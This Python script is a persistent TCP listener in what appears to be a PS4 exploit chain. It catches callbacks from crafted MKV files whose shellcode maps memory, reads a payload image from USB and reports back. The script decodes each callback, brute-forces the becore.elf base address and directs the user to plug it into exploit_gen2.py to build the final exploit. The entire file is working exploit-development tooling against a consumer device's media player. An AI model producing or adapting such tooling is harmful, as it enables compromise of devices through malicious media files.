#!/usr/bin/env python3
"""
brute_listener.py — Persistent TCP listener for bruteforce MKV callbacks.

Stays alive across multiple MKV attempts. Each MKV connects back on success.
Prints the base address + diagnostics when hit.

Usage:
  python brute_listener.py
  (keep running while you play diag_000, diag_001, ... on PS4)
"""
import socket, struct, sys

LISTEN_PORT = 9091
HEN_ADDR    = 0x926200000
IMAGE_SIZE  = 293532

srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(('0.0.0.0', LISTEN_PORT))
srv.listen(1)
srv.settimeout(45)

print(f'[*] brute_listener running on port {LISTEN_PORT}')
print(f'[*] Play diag_000_base80000000.mkv first, then 001, 002, ...')
print(f'[*] Ctrl-C to stop')
print()

attempt = 0
while True:
    attempt += 1
    print(f'[~] waiting for attempt {attempt} (play next MKV now)...', end='', flush=True)
    try:
        conn, addr = srv.accept()
        print(f'  CONNECTED from {addr[0]}')
        conn.settimeout(10)
        data = b''
        while len(data) < 40:
            chunk = conn.recv(1024)
            if not chunk: break
            data += chunk
        conn.close()
    except socket.timeout:
        print('  (no callback, MKV missed — play next one)')
        continue
    except KeyboardInterrupt:
        print('\n[*] stopped by user')
        srv.close()
        sys.exit(0)

    if len(data) < 36:
        print(f'  [!] only {len(data)} bytes received, expected 36 — partial callback')
        continue

    mmap_ret  = struct.unpack_from('<Q', data, 0)[0]
    fd        = struct.unpack_from('<i', data, 8)[0]
    read_ret  = struct.unpack_from('<q', data, 16)[0]
    buf_bytes = data[24:40].hex()

    print()
    print('=' * 60)
    print(f'  *** HIT on attempt {attempt} ***')
    print(f'  mmap result : 0x{mmap_ret:016x}  {"OK" if mmap_ret == HEN_ADDR else "FAIL (wrong addr)" if mmap_ret != 0xffffffffffffffff else "FAIL (mmap=-1)"}')
    print(f'  open fd     : {fd}  {"OK" if fd >= 0 else "FAIL (file not found)"}')
    print(f'  read ret    : {read_ret}  {"OK" if read_ret == IMAGE_SIZE else f"PARTIAL (expected {IMAGE_SIZE})"}')
    print(f'  buf[0:16]   : {buf_bytes}  {"OK" if buf_bytes.startswith("554889e5") else "WRONG"}')
    print('=' * 60)
    print()

    # Derive base from attempt number (brute_diag starts at 0x80000000, 2MB steps)
    base = 0x80000000 + (attempt - 1) * 0x200000
    print(f'  Likely becore.elf base: 0x{base:08x}')
    print(f'  Set BASE_ADDR = 0x{base:08x} in exploit_gen2.py')
    print()

    if mmap_ret == HEN_ADDR and fd >= 0 and read_ret == IMAGE_SIZE:
        print('[+] SHELLCODE WORKS FULLY — base confirmed, ready to build final exploit')
        break
    elif fd < 0:
        print('[!] open() failed — USB not mounted or /mnt path wrong in shellcode')
    elif mmap_ret == 0xffffffffffffffff:
        print('[!] mmap failed — 0x926200000 not available; adjust HEN_ADDR')
